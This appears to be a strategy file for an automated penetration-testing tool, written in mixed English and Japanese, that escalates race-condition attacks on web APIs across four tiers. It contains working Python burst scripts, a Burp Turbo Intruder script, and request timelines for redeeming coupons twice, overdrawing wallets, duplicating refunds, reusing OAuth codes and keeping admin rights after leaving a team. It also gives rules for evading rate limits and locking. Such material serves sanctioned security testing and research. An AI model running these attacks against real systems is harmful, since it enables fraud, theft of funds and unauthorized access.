---
type: race_condition
max_iterations: 4
---

# Race Condition Refinement Strategy

## Tier 1: Canonical 20-parallel burst

```python
import aiohttp, asyncio
async def burst(session, url, body, n=20):
    async def one():
        async with session.post(url, json=body) as r:
            return r.status, await r.text()
    return await asyncio.gather(*(one() for _ in range(n)))

# Run 3 times, observe parallel_success_count_exceeds_sequential
```

**ペイロード例**:
- POST /api/cart/coupon  body: {"code":"WELCOME10"}
- POST /api/redeem       body: {"code":"GIFT100"}
- POST /api/withdraw     body: {"amount":10}

**成功条件**: oracle signal-a (parallel_success_count > 1) AND signal-b (state_change confirms double_apply)。
**次 tier トリガー**: parallel_control が 1 success のみ AND target も 1 success (= asyncio gather でも timing 不足)。

## Tier 2: HTTP/2 single-packet

```python
# Burp Turbo Intruder script
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)
    for i in range(20):
        engine.queue(target.req)
    engine.start()
```

```python
# h2t.py / aiohttp HTTP/2 force
import httpx
async with httpx.AsyncClient(http2=True) as client:
    coros = [client.post(url, json=body) for _ in range(20)]
    results = await asyncio.gather(*coros)
    # last-byte sync via single TCP packet (HTTP/2 multiplexes streams)
```

**成功条件**: HTTP/2 multiplex で confirmed が出る (Tier 1 の HTTP/1.1 では出なかった場合)。
**次 tier トリガー**: 20 並列でも 1 success のみ → multi-step window が原因の可能性 → Tier 3。

## Tier 3: Multi-step window (validate / commit split)

```
# Many APIs split validation and commitment:
# T = 0ms:   POST /api/checkout/validate → returns nonce
# T = 100ms: POST /api/checkout/commit body: {"nonce":N}

# Race window = time between validate and commit

attack:
  T = 0ms:   POST /validate body: {"cart_id":1}      → nonce_1
  T = 0ms:   POST /validate body: {"cart_id":1}      → nonce_2 (concurrent)
  T = 50ms:  POST /commit body: {"nonce":nonce_1}    → success, decrements stock
  T = 50ms:  POST /commit body: {"nonce":nonce_2}    → success, decrements again

# Code path:
1. Send 20 validate requests in parallel → 20 nonces
2. Send all 20 commits with their nonces in parallel
3. Observe: how many commits succeed despite stock=1
```

**他のパターン**:
- pre-check API + execute API split (TOCTOU)
- account balance check + transfer split
- coupon check + apply split
- inventory check + reserve split
- 2FA verify + login split

**成功条件**: oracle signal-i5 (multi_step_window) で N+1 success。
**次 tier トリガー**: 各 step に独立 idempotency key → Tier 4。

## Tier 4: Cross-endpoint chain race / TOCTOU

```
# Cross-endpoint race
T1: POST /api/wallet/transfer  body: {"to":"X","amount":100}
T2: POST /api/wallet/withdraw  body: {"amount":100}
# Both succeed if balance check is non-atomic across endpoints
# Result: 100 sent to X + 100 withdrawn = 200 total (but balance was 100)

# Race + state-machine bypass
T1: POST /api/orders/<id>/refund  (initiate refund, balance += amount)
T2: POST /api/orders/<id>/refund  (concurrent, also balance += amount)
# Idempotency key may not cover refund-state transition

# Race in authorization
T1: POST /api/teams/<id>/leave    (remove self from team)
T2: POST /api/teams/<id>/admin    (still permitted because T1 not yet committed)
→ ex-member retains admin

# OAuth code race
T1: POST /token  with code=C1 → token T1
T2: POST /token  with code=C1 → token T2 (concurrent, before code invalidation propagates)

# Multi-account race (impossible without race)
T1 (account A): POST /api/marketplace/buy body: {"item":"limited","price":100}
T2 (account B): POST /api/marketplace/buy body: {"item":"limited","price":100}
# Both pay, only one item exists → marketplace ships duplicate or refunds fail

# Cluster-level race (multi-region)
T1: Asia region   POST /api/account/upgrade body: {"plan":"pro"}
T2: US region     POST /api/account/upgrade body: {"plan":"pro"}
# Eventually consistent backend may double-charge or lose data
```

**成功条件**: cross-endpoint state diff で oracle confirmed。
**尽きたら**: `refuted_with_all_tiers` → defense analysis。

## Tier Priority Rules

- 前回 oracle が **idempotency_token_enforced (r1)** → Tier 3 (multi-step) または Tier 4 (cross-endpoint で idempotency 範囲外)
- **locking_mechanism_visible (r2)** → Tier 2 (HTTP/2 multiplex でも対 lock を狙う) → 駄目なら Tier 4
- **rate_limited (r3)** → Tier 4 (rate limit を分散させる cross-account/region race)
- **partial_success_undermined (i1)** → Tier 2 (HTTP/2 で timing tighten)
- **different_endpoint_chain (i2)** → Tier 3 (multi-step) または Tier 4 (cross-endpoint)
- **time_of_check_separated (i3)** → Tier 3 (TOCTOU を狙って pre-check と execute を別 connection で並列)
- **idempotency_key_predictable (i4)** → Tier 3 (key を先回り送信)
- **multi_step_window (i5)** → Tier 3 で validate/commit を分離して攻撃

## tooling 推奨

- Burp Turbo Intruder (Python script で HTTP/2 single-packet)
- h2-go-fuzz, h2cSmuggler
- Python aiohttp + httpx (HTTP/2)
- Race condition reference: PortSwigger labs (HTTP/2 race condition series)
- 状態 snapshot: each iteration の前後で `GET /api/me` を取り、jq で diff 算出
- Repeatability: 同じ payload で 3 run 以上、success_count > 1 の再現性を確認 (false positive 防止)
